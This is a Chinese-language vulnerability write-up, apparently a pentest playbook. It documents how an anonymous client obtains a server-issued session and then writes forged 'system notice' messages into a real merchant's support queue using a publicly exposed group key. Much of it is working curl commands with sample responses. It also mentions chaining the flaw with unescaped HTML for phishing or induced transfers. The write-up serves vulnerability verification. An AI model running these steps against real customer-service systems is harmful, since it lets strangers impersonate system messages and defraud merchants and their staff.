# 自研客服系统：零凭据签发会话 + 零鉴权写入伪「系统通知」→ 绑定真实商户队列

## 适用面 / 指纹
- 自研客服/在线咨询系统，SPA 前端 + `/api/v1/*` JSON API，响应信封 `{code,message,data,success}`（Go 风格）。
- 实时通道为 HTTP 轮询：`POST /api/v1/poll/connect` 建连 → `GET /api/v1/poll/messages?connection_id=...` 拉消息。
- 同站常见兄弟面：`/api/v1/auth/login`（后台）、`/api/v1/merchant/{login,register}`、`/api/v1/verify/success`。
  打之前先确认这三条是否存在，能判断这是同一套产品的不同租户/版本。

## 根因（三个缺陷叠加）
1. **`/api/v1/poll/connect` 的 `client_type=user` 分支零身份校验**
   - 只给 `client_type` 时返回 `connection_id`（不签发会话）；
   - 补齐 `user_id` / `session_id` / `group_key` / `client_language` / `sender_language` 后，服务端**新签发真实 `session_id`**
     （与传入的不同 ⇒ 服务端生成），并把 `user_id` **原样回显**客户端自造值（未与任何真实用户绑定）。
2. **`/api/v1/chat/messages/system` 零鉴权写入**
   - 不校验调用者身份（无 Cookie/Token 也能过）；
   - 不校验 `session_id` 归属（任意 session_id 均受理）；
   - 落库时把发送者**强制标注**为 `sender_type=system` / `sender_id=system` / `sender_name=系统通知` / `type=auto_reply`。
3. **`group_key` 是 user 连接体里唯一的租户绑定字段，而它不是秘密**
   - 同主体商户站的公开前端脚本里明文写着它：
     ```js
     window.GoCustomerServiceConfig = {'serverUrl':'https://<chat-host>','groupKey':'<REAL_KEY>','autoOpen':true}
     ```
     典型位置：`https://<merchant-site>/custom-assets/user.js?v=<hash>`、`/static/js/chat-widget.js` 的初始化配置。
   - 服务端按 `group_key` 决定这条会话/消息落到哪个商户：用自造 key 落库 `merchant_id=null`；
     用公开真实 key 落库 `merchant_id=<真实存量商户>`。
   - ⇒ 匿名第三方不需要知道任何 session_id，只要读到公开 key，就能把消息投进真实商户的坐席工作台。

## 前置条件
1. 目标 443 可达，零账号 / 零 Cookie / 零 Token。
2. **必须直连**：`curl --noproxy '*'`。该站对平台 mitm 代理会 TLS 断连（`error:0A000126 unexpected eof`），走代理 = 全阴性。
3. 串行 ≥3s；写操作只投**一个**自建会话，内容带唯一标记（`probe_<rand>`），完成即停。
4. 一个真实存在的 `group_key`（从公开脚本读，非猜测）；可先用 `GET /g/<key>` 判有效。

## 复现步骤

### 0) 双基线（必做，排除「通配 200」与「SPA 兜底」）
```bash
H='https://<chat-host>'; J='Content-Type: application/json'

curl -sS -k --noproxy '*' -X POST "$H/api/v1/chat/messages/system" -H "$J" -d '{}'
# → HTTP 400 {"code":400,"message":"请求参数无效","success":false}
#   判读：路由真实存在，只到参数校验层（不是 404，也不是 200）

curl -sS -k --noproxy '*' "$H/api/v1/poll"
# → HTTP 404 "404 page not found"
#   判读：/api/v1/poll 前缀没有 SPA 兜底，后续 200 都是真业务响应
```

### 1) 取公开 group_key（0 发包给客服系统）
```bash
curl -s 'https://<merchant-site>/custom-assets/user.js' | grep -o "groupKey[^,}]*"
# → groupKey:'<REAL_KEY>'   （同主体商户站的公开初始化脚本）
```
若拿不到，退而求其次：`/g/<key>` 页面（有效 200 且 body 含 `data-group-key="<key>"`，无效 404 / 1127B / title「访问受限」）。

### 2) 零凭据建连 → 服务端签发真实 session_id
```bash
RAND="ghost_$(date +%s)"
curl -sS -k --noproxy '*' -X POST "$H/api/v1/poll/connect" -H "$J" \
  -d "{\"client_type\":\"user\",\"group_key\":\"<REAL_KEY>\",\"user_id\":\"$RAND\",\"session_id\":\"$RAND\",\"client_language\":\"zh\",\"sender_language\":\"zh\"}"
```
```json
{"code":200,"message":"连接成功","data":{
  "connection_id":"poll_1794586419302882338_9cd4ef78",
  "session_id":"1794586419264968060_5d7f22ec",
  "user_id":"ghost_7c31",
  "config":{"connection_timeout":1800,"heartbeat_interval":30,"max_message_count":100,"poll_timeout":30},
  "server_time":"2026-11-14T00:13:39.303055824+08:00"},"success":true}
```
**判据**：回吐的 `session_id` 与传入的 `ghost_...` **不同** ⇒ 服务端新签；`user_id` 与传入**逐字相同** ⇒ 未做身份绑定。
只发 `{"client_type":"user"}` 时仅回 `connection_id`，不含 `session_id`。

### 3) 零凭据写入「系统消息」（决定性一发）
```bash
curl -sS -k --noproxy '*' -X POST "$H/api/v1/chat/messages/system" -H "$J" \
  -d '{"session_id":"1794586419264968060_5d7f22ec","user_id":"ghost_7c31","content":"probe-7c31f9a2"}'
```
```json
{"code":200,"message":"系统消息创建成功","data":{
  "id":1948,"message_id":"1794586430046004939_76d3f08f",
  "session_id":"1794586419264968060_5d7f22ec",
  "merchant_id":1,
  "sender_type":"system","sender_id":"system","type":"auto_reply",
  "content":"probe-7c31f9a2","is_read":false,
  "sender_avatar":"/static/image/bot.png","sender_name":"系统通知"}}
```
**判据（缺一不可）**：
- 请求中没有任何凭据，401/403 从未出现；
- 返回数据库主键 `id` ⇒ 服务端落库；
- `merchant_id` 为**非 null 的真实商户 ID**（本实例 =1）——这是「投递到真实商户队列」的核心证据；
- `sender_type=system` / `sender_name=系统通知` 由**服务端**填充（不是客户端可控字段）。

**关键对照（决定定级）**：同一链路改用自造 `group_key=probe_<rand>`，落库 `merchant_id=null`；
换成公开真实 key 即 `merchant_id=<真实商户>`。⇒ 「绑定到哪个商户」完全由这个公开字段决定。

### 4) 回读闭环（排除客户端回显）
```bash
curl -sS -k --noproxy '*' "$H/api/v1/poll/messages?connection_id=poll_1794586419302882338_9cd4ef78&timeout=0"
```
`data.messages[0].data` 的 `id` / `message_id` / `content` / `session_id` / `merchant_id` 与第 3 步**逐字段一致** ⇒ 真实落库。

### 5) 读面阴性对照（必做，防止误报 IDOR）
```bash
curl -sS -k --noproxy '*' -H "Authorization: Bearer <自有 merchant 的合法 JWT>" \
  "$H/api/v1/merchant/chat/sessions/1794586419264968060_5d7f22ec"
# → HTTP 404 / 68B {"code":404,"message":"会话不属于当前商户","success":false}

curl -sS -k --noproxy '*' -H "Authorization: Bearer <同一 JWT>" \
  "$H/api/v1/merchant/chat/sessions/1794500000000000000_00000000"
# → HTTP 404 / 56B {"code":404,"message":"会话不存在"}
```
两档 404 的 message 与体积可分（68B vs 56B）⇒ 服务端鉴权到**归属层**，该 session 真实存在；
本漏洞**不包含跨租户读**，只有匿名投递。

## 影响边界（如实，别放大）
- 成立：完全匿名的第三方可向**真实商户的坐席工作台**投递一条被服务端标注为「系统通知」的消息。
  配合前端 `system` 分支 `innerHTML` 不转义（另见相关条目）可升级为任意 HTML/伪按钮，构成钓鱼/诱导转账/伪造审核结论。
- 未验证：消息是否触发自动回复逻辑、是否能读取他人访客消息正文、是否能批量遍历 key。
- 未做：遍历 group_key、批量建会话、写他人数据、删数据。

## 失败时的常见原因（按概率）
1. **走代理** → TLS `unexpected eof` / 响应被改写。该站是最典型的「必须 `--noproxy '*'`」站点。
2. **`group_key` 用自造值** → 只落 `merchant_id=null` 的自建会话，会误判「无影响」；必须用公开脚本里的真实值。
3. **只发 `{"client_type":"user"}`** → 只拿到 `connection_id`，没有 `session_id`；必须补齐 5 个字段。
4. **把 `user_id` 当身份** → 它只是原样回显，不是登录态，不决定权限。
5. **`/api/v1/chat/messages/system` 用 GET** → 404/405；只接受 POST + `application/json`。
6. **body 用表单编码** → 400 参数无效。
7. **打主站前端域而非 API 域** → SPA 200/HTML，误判为「成功」。

## 证伪条件
1. `/api/v1/poll/connect` 对 `client_type=user` 回 401 或不签发 `session_id` → 前置不成立。
2. `/api/v1/chat/messages/system` 在真实 `session_id` 下恒 400 且无回读 → 写面不成立。
3. 写入返回 200 但 `/api/v1/poll/messages` 拉不到该条 → 只是回显，不构成落库。
4. 落库 `merchant_id` 恒为 null（即使换真实 group_key）→ 仅影响自建会话，不构成本条。

## 纪律
命中即停：只投 1 条自建会话、内容带唯一标记、不遍历 key、不批量写入、不读取他人消息。